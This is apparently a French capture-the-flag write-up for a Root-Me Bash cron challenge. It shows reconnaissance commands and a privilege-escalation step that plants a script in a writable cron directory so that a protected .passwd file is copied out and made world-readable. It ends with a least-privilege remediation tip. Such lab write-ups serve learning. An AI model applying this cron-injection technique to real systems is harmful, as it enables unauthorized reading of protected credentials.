# \[Root-Me\] App \- Script — Bash \- cron

---

## 1\. Reconnnaissance

```sh
app-script-ch4@challenge02:~$ ls
ch4  cron.d
app-script-ch4@challenge02:~$ sudo -l
[sudo] Mot de passe de app-script-ch4 : 
Désolé, l'utilisateur app-script-ch4 ne peut pas utiliser sudo sur challenge02.
app-script-ch4@challenge02:~$ crontab -e
You (app-script-ch4) are not allowed to use this program (crontab)
See crontab(1) for more information
app-script-ch4@challenge02:~$ ls -la
total 24
dr-xr-x---  2 app-script-ch4-cracked app-script-ch4         4096 déc.  10  2021 .
drwxr-xr-x 25 root                   root                   4096 sept.  5  2023 ..
-r-xr-x---  1 app-script-ch4-cracked app-script-ch4          767 déc.  10  2021 ch4
lrwxrwxrwx  1 root                   root                     11 déc.  10  2021 cron.d -> /tmp/._cron
-rw-r-----  1 root                   root                     42 déc.  10  2021 .git
-r--r-----  1 app-script-ch4-cracked app-script-ch4-cracked   16 déc.  10  2021 .passwd
-r--------  1 root                   root                    629 déc.  10  2021 ._perms
app-script-ch4@challenge02:~$ ls cron.d
ls: impossible d'ouvrir le répertoire 'cron.d': Permission non accordée
```

Point clé :

- On peut écrire dans le dossier cron donc on peut essayer d’y faire passer un payload.

---

## 2\. Exploitation

```sh
app-script-ch4@challenge02:~$ cat > cron.d/cc.sh << 'EOF'
> #!/bin/bash
> cat /challenge/app-script/ch4/.passwd > /tmp/flag4
> chmod 644 /tmp/flag4
> EOF
app-script-ch4@challenge02:~$ chmod o+rx cron.d/cc.sh
app-script-ch4@challenge02:~$ cat /tmp/flag4
**************
```

&nbsp;

Explication :

- Ch4 lance le contenu de cron.d avec les droits suffisant pour lire .passwd. Donc on a juste à l’utiliser pour lire le fichier.

---

## 4\. Solution

Il aurait fallu appliquer le principe du moindre privilège et ne pas laisser l’utilisateur écrire dans cron.d par exemple.

---

